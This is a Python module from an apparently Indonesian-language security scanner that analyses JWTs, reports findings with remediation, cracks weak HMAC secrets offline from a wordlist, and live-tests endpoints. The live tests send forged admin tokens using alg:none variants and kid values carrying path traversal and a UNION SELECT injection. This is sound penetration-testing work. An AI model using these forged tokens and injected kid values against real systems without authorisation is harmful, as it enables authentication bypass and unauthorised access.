"""JWT analyzer & auth testing: claim analysis, alg:none, weak HMAC secret (offline), kid injection."""
from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import time
from typing import Any, Callable

from ...core import wordlist
from ...core.findings import Finding
from ...core.http import HttpClient, RequestBudgetExceeded

ALG_NONE_VARIANTS = ("none", "None", "NONE", "nOnE")
_HMAC_ALGS = {"HS256": hashlib.sha256, "HS384": hashlib.sha384, "HS512": hashlib.sha512}
_KNOWN_ALGS = set(_HMAC_ALGS) | {"RS256", "RS384", "RS512", "ES256", "ES384", "ES512", "PS256", "PS384", "PS512", "EdDSA"}
SUSPICIOUS_KID_RE = re.compile(r"(?:\.\.|/|\\|\x00|%2e%2e|%2f|%5c)", re.I)
SQLI_KID_RE = re.compile(r"(?:'|\"|\bunion\b|\bselect\b|--|#|;)", re.I)
_LONG_EXPIRY_SECONDS = 365 * 24 * 3600


# ---------------------------------------------------------------------------
# Base64url
# ---------------------------------------------------------------------------
def b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def b64url_decode(text: str) -> bytes:
    pad = "=" * (-len(text) % 4)
    return base64.urlsafe_b64decode(text + pad)


def _json_segment(raw: str) -> Any:
    return json.loads(b64url_decode(raw).decode("utf-8"))


def strip_bearer(token: str) -> str:
    t = str(token or "").strip()
    if t.lower().startswith("bearer "):
        t = t[7:].strip()
    return t


def decode_jwt(token: str) -> dict[str, Any]:
    """Dekode JWT tanpa verifikasi tanda tangan.

    ``valid`` berarti struktur & segmen header/payload bisa didekode (bukan berarti
    signature valid). Signature tidak pernah diverifikasi di sini.
    """
    raw = strip_bearer(token)
    out: dict[str, Any] = {
        "token": raw, "valid": False, "header": {}, "payload": {}, "signature": "",
        "signing_input": "", "error": "", "parts": 0,
    }
    if not raw:
        out["error"] = "token kosong"
        return out
    parts = raw.split(".")
    out["parts"] = len(parts)
    if len(parts) < 2:
        out["error"] = "token bukan JWT (butuh minimal header.payload)"
        return out
    try:
        header = _json_segment(parts[0])
        payload = _json_segment(parts[1])
    except Exception as exc:  # noqa: BLE001
        out["error"] = f"gagal mendekode segmen JWT: {str(exc)[:120]}"
        return out
    if not isinstance(header, dict) or not isinstance(payload, dict):
        out["error"] = "header/payload JWT bukan objek JSON"
        return out
    out.update({
        "valid": True, "header": header, "payload": payload,
        "signature": parts[2] if len(parts) > 2 else "",
        "signing_input": f"{parts[0]}.{parts[1]}",
    })
    return out


# ---------------------------------------------------------------------------
# Persistensi token untuk live test
# ---------------------------------------------------------------------------
def _build_token(header: dict[str, Any], payload: dict[str, Any], signature: str = "") -> str:
    h = b64url_encode(json.dumps(header, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
    p = b64url_encode(json.dumps(payload, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
    return f"{h}.{p}.{signature}"


def _sign_hs(alg: str, signing_input: str, secret: str | bytes) -> str:
    digest = _HMAC_ALGS.get(alg, hashlib.sha256)
    key = secret.encode("utf-8") if isinstance(secret, str) else secret
    sig = hmac.new(key, signing_input.encode("ascii"), digest).digest()
    return b64url_encode(sig)


def _default_payload(exp_offset: int = 3600) -> dict[str, Any]:
    now = int(time.time())
    return {"sub": "admin", "role": "admin", "iat": now, "exp": now + exp_offset}


# ---------------------------------------------------------------------------
# Analisis statis
# ---------------------------------------------------------------------------
def analyze_token(token: str, *, now: float | None = None) -> dict[str, Any]:
    """Analisis klaim & header JWT; return dict berisi decoded + issues + info."""
    decoded = decode_jwt(token)
    now = time.time() if now is None else float(now)
    issues: list[dict[str, Any]] = []
    info: dict[str, Any] = {}
    if not decoded.get("valid"):
        return {**decoded, "issues": issues, "info": info}
    header = decoded["header"] or {}
    payload = decoded["payload"] or {}
    alg = str(header.get("alg") or "")
    info["alg"] = alg
    info["typ"] = header.get("typ")
    info["kid"] = header.get("kid")
    claims_present = sorted(payload.keys())
    info["claims"] = claims_present
    info["signature_present"] = bool(decoded.get("signature"))
    info["exp"] = payload.get("exp")
    info["iat"] = payload.get("iat")
    info["nbf"] = payload.get("nbf")
    info["iss"] = payload.get("iss")
    info["aud"] = payload.get("aud")
    info["sub"] = payload.get("sub")
    if "exp" in payload:
        info["expires_in_seconds"] = int(payload["exp"]) - int(now) if isinstance(payload["exp"], (int, float)) else None

    def add(code: str, severity: str, title: str, detail: str, *, cwe: str = "CWE-347", cvss: float | None = None) -> None:
        issues.append({"code": code, "severity": severity, "title": title, "detail": detail, "cwe": cwe, "cvss": cvss})

    # alg none / kosong
    if not alg or alg.lower() == "none":
        add("alg_none", "critical", "JWT memakai algoritma 'none' / kosong",
            f"Header alg = {alg!r}. Token tanpa algoritma tanda tangan dapat diterima bila server tidak mewajibkan verifikasi.",
            cvss=9.1)
    elif alg not in _KNOWN_ALGS:
        add("alg_unknown", "low", f"Algoritma JWT tidak dikenal: {alg}", "Verifikasi whitelist algoritma di server.", cvss=3.7)
    # signature kosong
    if not decoded.get("signature"):
        add("missing_signature", "critical", "JWT tanpa signature (segmen signature kosong)",
            "Token memiliki signature kosong; bila diterima server berarti verifikasi tidak dijalankan.", cvss=9.1)
    # exp
    if "exp" not in payload:
        add("no_exp", "medium", "JWT tidak memiliki klaim kedaluwarsa (exp)",
            "Token tanpa exp berlaku selamanya bila bocor; tidak ada rotasi otomatis.", cwe="CWE-613", cvss=5.3)
    else:
        exp = payload.get("exp")
        if not isinstance(exp, (int, float)):
            add("exp_invalid", "medium", "Klaim exp bukan angka", f"exp = {exp!r}", cwe="CWE-613", cvss=4.3)
        else:
            if exp < now:
                add("expired", "info", "Token sudah kedaluwarsa", f"exp {int(exp)} < sekarang {int(now)} (selisih {int(now - exp)} dtk).", cvss=None)
            span = None
            iat = payload.get("iat")
            if isinstance(iat, (int, float)) and exp > iat:
                span = exp - iat
            if span is not None and span > _LONG_EXPIRY_SECONDS:
                add("long_expiry", "low", "Masa berlaku JWT sangat panjang",
                    f"exp - iat = {int(span / 86400)} hari (> 365 hari).", cwe="CWE-613", cvss=3.1)
    if "nbf" in payload and isinstance(payload["nbf"], (int, float)) and payload["nbf"] > now:
        add("not_yet_valid", "low", "Klaim nbf berada di masa depan", f"nbf {int(payload['nbf'])} > sekarang {int(now)}.", cwe="CWE-613", cvss=2.6)
    # kid
    kid = header.get("kid")
    if kid is not None:
        kid_s = str(kid)
        if SUSPICIOUS_KID_RE.search(kid_s):
            add("kid_traversal", "medium", "Header kid memuat karakter path traversal",
                f"kid = {kid_s[:120]!r}; berpotensi membaca file kunci sembarang / null byte.", cwe="CWE-22", cvss=6.5)
        if SQLI_KID_RE.search(kid_s):
            add("kid_sqli", "medium", "Header kid memuat karakter mirip SQL injection",
                f"kid = {kid_s[:120]!r}; bila dipakai di query DB dapat dimanipulasi.", cwe="CWE-89", cvss=6.5)
    # jku / x5u / jwk
    for key in ("jku", "x5u"):
        if header.get(key):
            add(f"{key}_url", "medium", f"JWT header memuat {key} (URL kunci eksternal)",
                f"{key} = {str(header[key])[:160]}; pastikan server hanya mengambil kunci dari allowlist domain tepercaya.", cwe="CWE-918", cvss=5.9)
    if isinstance(header.get("jwk"), dict):
        add("embedded_jwk", "medium", "JWT header memuat JWK tertanam (embedded jwk)",
            "Server yang memercayai jwk dari token dapat diserang dengan kunci penyerang.", cwe="CWE-347", cvss=6.5)
    if header.get("crit"):
        info["crit"] = header.get("crit")
    # klaim sensitif
    for claim in ("role", "admin", "is_admin", "isAdmin", "scope", "scopes", "permissions"):
        if claim in payload:
            info.setdefault("sensitive_claims", {})[claim] = payload[claim]
    return {**decoded, "issues": issues, "info": info, "alg": alg}


def jwt_findings(token_or_analysis: str | dict[str, Any], target: str = "jwt") -> list[Finding]:
    """Ubah hasil analyze_token menjadi daftar Finding (severity mengikuti isu)."""
    analysis = analyze_token(token_or_analysis) if isinstance(token_or_analysis, str) else token_or_analysis
    findings: list[Finding] = []
    if not analysis or not analysis.get("valid"):
        return findings
    header = analysis.get("header") or {}
    for issue in analysis.get("issues") or []:
        findings.append(Finding(
            target=target, module="vuln/jwt", name=issue["title"],
            severity=issue.get("severity") or "info", confidence="high" if issue.get("code") in ("alg_none", "missing_signature") else "medium",
            evidence=(
                f"Header: {json.dumps(header, ensure_ascii=False)[:400]}\n"
                f"Detail: {issue['detail']}\n"
                f"Algoritma: {analysis.get('alg') or '-'} · signature ada: {'ya' if (analysis.get('info') or {}).get('signature_present') else 'tidak'}"
            ),
            remediation={
                "alg_none": "Tolak token dengan alg 'none'; verifikasi signature dengan algoritma yang di-whitelist.",
                "missing_signature": "Wajibkan signature valid; jangan menerima JWT tanpa segmen signature.",
                "no_exp": "Sertakan klaim exp pendek (mis. 15 menit–1 jam) dan terapkan rotasi refresh token.",
                "exp_invalid": "Validasi tipe & nilai exp di server; tolak token dengan exp tidak valid.",
                "long_expiry": "Gunakan masa berlaku token yang pendek dan mekanisme refresh/rotasi.",
                "not_yet_valid": "Tolak token sebelum nbf; sinkronkan jam server (NTP).",
                "kid_traversal": "Jangan gunakan kid sebagai path file langsung; petakan kid ke kunci lewat allowlist/ID.",
                "kid_sqli": "Jangan menyisipkan kid ke query SQL; gunakan parameterized query dan allowlist kid.",
                "jku_url": "Batasi jku ke allowlist domain tepercaya atau abaikan jku dari token.",
                "x5u_url": "Batasi x5u ke allowlist domain tepercaya atau abaikan x5u dari token.",
                "embedded_jwk": "Jangan memercayai jwk yang ditanam di token; gunakan kunci server yang dikonfigurasi.",
                "alg_unknown": "Whitelist algoritma yang didukung dan tolak algoritma lain.",
            }.get(issue.get("code", ""), "Terapkan verifikasi JWT sesuai praktik terbaik (algoritma whitelist, exp, rotasi kunci)."),
            cwe=issue.get("cwe") or "CWE-347", cvss=issue.get("cvss"),
            meta={"code": issue.get("code"), "alg": analysis.get("alg")},
        ))
    return findings


# ---------------------------------------------------------------------------
# Weak HMAC secret (offline wordlist)
# ---------------------------------------------------------------------------
def crack_hmac(token: str, words: list[str]) -> tuple[str | None, int]:
    """Coba tebak secret HMAC dari daftar kata (offline). Return (secret|None, tried)."""
    decoded = decode_jwt(token)
    if not decoded.get("valid") or not decoded.get("signature"):
        return None, 0
    alg = str(decoded["header"].get("alg") or "")
    if alg not in _HMAC_ALGS:
        return None, 0
    try:
        actual = b64url_decode(decoded["signature"])
    except Exception:
        return None, 0
    signing_input = decoded["signing_input"].encode("ascii")
    tried = 0
    for word in words:
        if word is None:
            continue
        candidate = str(word)
        tried += 1
        expected = hmac.new(candidate.encode("utf-8"), signing_input, _HMAC_ALGS[alg]).digest()
        if hmac.compare_digest(expected, actual):
            return candidate, tried
    return None, tried


def _mask_secret(secret: str) -> str:
    if len(secret) <= 3:
        return "*" * len(secret)
    if len(secret) <= 6:
        return secret[0] + "*" * (len(secret) - 2) + secret[-1]
    return secret[:2] + "*" * min(8, len(secret) - 4) + secret[-2:]


def test_weak_secret(token: str, wordlist_name: str = "jwt-secrets.txt", extra: list[str] | None = None) -> dict[str, Any]:
    """Uji apakah JWT HMAC ditandatangani dengan secret lemah dari wordlist (offline)."""
    decoded = decode_jwt(token)
    alg = str(decoded["header"].get("alg") or "") if decoded.get("valid") else ""
    base: dict[str, Any] = {
        "found": False, "secret": None, "secret_masked": "", "alg": alg, "tried": 0,
        "wordlist": wordlist_name, "skipped_reason": "",
    }
    if not decoded.get("valid"):
        base["skipped_reason"] = "token tidak valid"
        return base
    if alg not in _HMAC_ALGS:
        base["skipped_reason"] = f"algoritma {alg or '-'} bukan HMAC (uji wordlist hanya untuk HS256/384/512)"
        return base
    if not decoded.get("signature"):
        base["skipped_reason"] = "token tanpa signature"
        return base
    words: list[str] = []
    seen: set[str] = set()
    for line in wordlist.load_lines(wordlist_name, limit=100_000):
        if line not in seen:
            seen.add(line)
            words.append(line)
    for e in extra or []:
        s = str(e)
        if s and s not in seen:
            seen.add(s)
            words.append(s)
    secret, tried = crack_hmac(token, words)
    base["tried"] = tried
    if secret is not None:
        base.update({"found": True, "secret": secret, "secret_masked": _mask_secret(secret)})
    return base


def _weak_secret_finding(weak: dict[str, Any], target: str) -> Finding | None:
    if not weak or not weak.get("found"):
        return None
    return Finding(
        target=target, module="vuln/jwt/weak-secret",
        name=f"JWT HMAC diamankan dengan secret lemah (ditemukan di {weak.get('wordlist')})",
        severity="critical", confidence="high",
        evidence=(
            f"Algoritma: {weak.get('alg')}\n"
            f"Secret (masked): {weak.get('secret_masked')}\n"
            f"Panjang secret: {len(weak.get('secret') or '')} karakter\n"
            f"Ditemukan setelah {weak.get('tried')} percobaan offline dari wordlist {weak.get('wordlist')}.\n"
            "Dengan secret ini penyerang dapat memalsukan token JWT apa pun."
        ),
        remediation=(
            "Ganti secret dengan nilai acak kriptografis minimal 256-bit (32 byte random), simpan di secret manager/env, "
            "rotasi semua token yang ada, dan pertimbangkan algoritma asimetris (RS256/ES256)."
        ),
        cwe="CWE-521", cvss=9.8,
        meta={"alg": weak.get("alg"), "wordlist": weak.get("wordlist"), "tried": weak.get("tried")},
    )


# ---------------------------------------------------------------------------
# Live tests (alg:none & kid injection)
# ---------------------------------------------------------------------------
async def _send_token(client: HttpClient, url: str, token: str, *, header_name: str, prefix: str, method: str):
    return await client.request(
        method.upper(), url,
        headers={"Authorization": f"Bearer {token}"} if header_name.lower() == "authorization" and prefix == "Bearer " else {header_name: f"{prefix}{token}"},
        follow_redirects=False, retry_on_block=False, timeout=15.0,
    )


def _looks_login(resp) -> bool:
    try:
        loc = (resp.headers.get("location") or "").lower()
        if "login" in loc or "signin" in loc or "auth" in loc:
            return True
        ctype = (resp.headers.get("content-type") or "").lower()
        if "html" in ctype:
            body = resp.text[:3000].lower()
            return ("login" in body or "sign in" in body or "masuk" in body) and "logout" not in body
    except Exception:
        pass
    return False


def _accepted(resp, baseline_status: int | None) -> bool:
    """2xx untuk token palsu dianggap bypass hanya bila token invalid ditolak/di-redirect."""
    if not (200 <= resp.status_code < 300):
        return False
    if _looks_login(resp):
        return False
    if baseline_status is None:
        return False
    if 200 <= baseline_status < 300:
        return False  # endpoint publik terhadap token invalid → tidak konklusif
    return True


async def test_alg_none(
    client: HttpClient,
    url: str,
    token: str | None = None,
    *,
    header_name: str = "Authorization",
    prefix: str = "Bearer ",
    method: str = "GET",
    payload: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Coba token alg:none (signature kosong) ke endpoint terproteksi."""
    decoded = decode_jwt(token) if token else {"valid": False}
    pl = dict(payload) if payload else (dict(decoded["payload"]) if decoded.get("valid") and decoded.get("payload") else _default_payload())
    result: dict[str, Any] = {
        "tested": 0, "vulnerable": False, "variant": "", "status": 0, "baseline_status": 0,
        "variants": [], "error": "",
    }
    # baseline: token invalid → harusnya 401/403
    baseline_status = None
    try:
        base_resp = await _send_token(client, url, "goodseye.invalid.token", header_name=header_name, prefix=prefix, method=method)
        baseline_status = base_resp.status_code
        result["baseline_status"] = baseline_status
    except RequestBudgetExceeded:
        raise
    except Exception as exc:  # noqa: BLE001
        result["error"] = f"baseline gagal: {str(exc)[:160]}"
        return result
    for alg in ALG_NONE_VARIANTS:
        header = {"alg": alg, "typ": "JWT"}
        if decoded.get("valid") and isinstance(decoded["header"].get("kid"), str):
            header["kid"] = decoded["header"]["kid"]
        for sig_suffix in ("", "x"):
            variant = _build_token(header, pl, sig_suffix)
            try:
                resp = await _send_token(client, url, variant, header_name=header_name, prefix=prefix, method=method)
            except RequestBudgetExceeded:
                raise
            except Exception as exc:  # noqa: BLE001
                result["variants"].append({"alg": alg, "error": str(exc)[:160]})
                continue
            result["tested"] += 1
            accepted = _accepted(resp, baseline_status)
            result["variants"].append({
                "alg": alg, "sig_suffix": sig_suffix or "(kosong)", "status": resp.status_code,
                "length": len(resp.content), "accepted": accepted,
            })
            if accepted:
                result.update({"vulnerable": True, "variant": f"alg={alg}, signature={sig_suffix or 'kosong'}", "status": resp.status_code})
                return result
    return result


async def test_kid_injection(
    client: HttpClient,
    url: str,
    token: str | None = None,
    *,
    header_name: str = "Authorization",
    prefix: str = "Bearer ",
    method: str = "GET",
    payload: dict[str, Any] | None = None,
) -> dict[str, Any]:
    """Coba kid path traversal / SQLi sambil menandatangani token dengan kunci kosong."""
    decoded = decode_jwt(token) if token else {"valid": False}
    pl = dict(payload) if payload else (dict(decoded["payload"]) if decoded.get("valid") and decoded.get("payload") else _default_payload())
    result: dict[str, Any] = {
        "tested": 0, "vulnerable": False, "variant": "", "status": 0, "baseline_status": 0,
        "variants": [], "error": "",
    }
    try:
        base_resp = await _send_token(client, url, "goodseye.invalid.token", header_name=header_name, prefix=prefix, method=method)
        baseline_status = base_resp.status_code
        result["baseline_status"] = baseline_status
    except RequestBudgetExceeded:
        raise
    except Exception as exc:  # noqa: BLE001
        result["error"] = f"baseline gagal: {str(exc)[:160]}"
        return result
    kid_values = [
        "../../../../../../dev/null",
        "../../../../../../../../../../dev/null",
        "/dev/null",
        "..\\..\\..\\..\\..\\..\\windows\\win.ini",
        "' UNION SELECT 'goodseye'-- -",
    ]
    for kid in kid_values:
        for key in ("", "goodseye"):
            header = {"alg": "HS256", "typ": "JWT", "kid": kid}
            signing_input = (
                b64url_encode(json.dumps(header, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
                + "." + b64url_encode(json.dumps(pl, separators=(",", ":"), ensure_ascii=False).encode("utf-8"))
            )
            sig = _sign_hs("HS256", signing_input, key)
            variant = f"{signing_input}.{sig}"
            try:
                resp = await _send_token(client, url, variant, header_name=header_name, prefix=prefix, method=method)
            except RequestBudgetExceeded:
                raise
            except Exception as exc:  # noqa: BLE001
                result["variants"].append({"kid": kid[:60], "key": key or "(kosong)", "error": str(exc)[:160]})
                continue
            result["tested"] += 1
            accepted = _accepted(resp, baseline_status)
            result["variants"].append({
                "kid": kid[:60], "key": key or "(kosong)", "status": resp.status_code,
                "length": len(resp.content), "accepted": accepted,
            })
            if accepted:
                result.update({"vulnerable": True, "variant": f"kid={kid[:60]!r}, key={(key or 'kosong')!r}", "status": resp.status_code})
                return result
    return result


def _live_finding(test: dict[str, Any], kind: str, target: str) -> Finding | None:
    if not test or not test.get("vulnerable"):
        return None
    if kind == "alg_none":
        return Finding(
            target=target, module="vuln/jwt/alg-none",
            name="Endpoint menerima JWT alg:none (bypass autentikasi)",
            severity="critical", confidence="high",
            evidence=(
                f"URL diuji: {target}\nVarian diterima: {test.get('variant')}\n"
                f"HTTP {test.get('status')} (baseline token invalid: HTTP {test.get('baseline_status')})\n"
                f"{test.get('tested')} varian diuji; server mengembalikan respons sukses untuk token tanpa signature valid."
            ),
            remediation=(
                "Tolak alg 'none'/kosong; verifikasi signature memakai algoritma yang di-whitelist dan kunci dari konfigurasi server."
            ),
            cwe="CWE-347", cvss=9.8, meta={"variant": test.get("variant"), "status": test.get("status")},
        )
    if kind == "kid_injection":
        return Finding(
            target=target, module="vuln/jwt/kid-injection",
            name="Endpoint rentan JWT kid injection (token palsu diterima)",
            severity="critical", confidence="high",
            evidence=(
                f"URL diuji: {target}\nVarian diterima: {test.get('variant')}\n"
                f"HTTP {test.get('status')} (baseline token invalid: HTTP {test.get('baseline_status')})\n"
                "Token yang ditandatangani dengan kunci kosong/tebakan sambil memanipulasi kid diterima server."
            ),
            remediation=(
                "Petakan kid ke kunci melalui allowlist/ID internal (bukan path file atau query SQL), gunakan kunci acak kuat, dan tolak kid tak dikenal."
            ),
            cwe="CWE-347", cvss=9.8, meta={"variant": test.get("variant"), "status": test.get("status")},
        )
    return None


# ---------------------------------------------------------------------------
# Orchestrator
# ---------------------------------------------------------------------------
async def run_jwt(
    client: HttpClient | None,
    token: str,
    *,
    test_url: str | None = None,
    header_name: str = "Authorization",
    prefix: str = "Bearer ",
    method: str = "GET",
    log: Callable[[str], None] | None = None,
) -> dict[str, Any]:
    """Analisis JWT offline + uji weak secret + (opsional) live test alg:none & kid."""
    decoded = decode_jwt(token)
    target = test_url or "jwt"
    analysis = analyze_token(token)
    findings = jwt_findings(analysis, target=target)
    weak = test_weak_secret(token)
    wf = _weak_secret_finding(weak, target)
    if wf:
        findings.append(wf)
    live: dict[str, Any] = {"alg_none": None, "kid_injection": None}
    if client is not None and test_url:
        if analysis.get("valid"):
            try:
                live["alg_none"] = await test_alg_none(client, test_url, token, header_name=header_name, prefix=prefix, method=method)
            except RequestBudgetExceeded:
                live["alg_none"] = {"tested": 0, "vulnerable": False, "error": "budget request tercapai"}
            except Exception as exc:  # noqa: BLE001
                live["alg_none"] = {"tested": 0, "vulnerable": False, "error": str(exc)[:160]}
            lf = _live_finding(live["alg_none"], "alg_none", target)
            if lf:
                findings.append(lf)
            try:
                live["kid_injection"] = await test_kid_injection(client, test_url, token, header_name=header_name, prefix=prefix, method=method)
            except RequestBudgetExceeded:
                live["kid_injection"] = {"tested": 0, "vulnerable": False, "error": "budget request tercapai"}
            except Exception as exc:  # noqa: BLE001
                live["kid_injection"] = {"tested": 0, "vulnerable": False, "error": str(exc)[:160]}
            lf2 = _live_finding(live["kid_injection"], "kid_injection", target)
            if lf2:
                findings.append(lf2)
    # buang raw secret (bila ada) dari weak_secret sebelum dikembalikan ke pemanggil umum? tetap sediakan masked.
    weak_public = {k: v for k, v in weak.items() if k != "secret"}
    if log:
        log(f"  JWT: alg={analysis.get('alg') or '-'}, {len(analysis.get('issues') or [])} isu statis, "
            f"weak secret={'YA' if weak.get('found') else 'tidak'}"
            + (f", live test: alg_none={'rentan' if (live.get('alg_none') or {}).get('vulnerable') else 'aman/tidak diuji'}, "
               f"kid={'rentan' if (live.get('kid_injection') or {}).get('vulnerable') else 'aman/tidak diuji'}" if test_url else ""))
    return {
        "analysis": {k: v for k, v in analysis.items() if k not in ("token", "signing_input")},
        "findings": findings, "weak_secret": weak_public, "live_tests": live,
    }
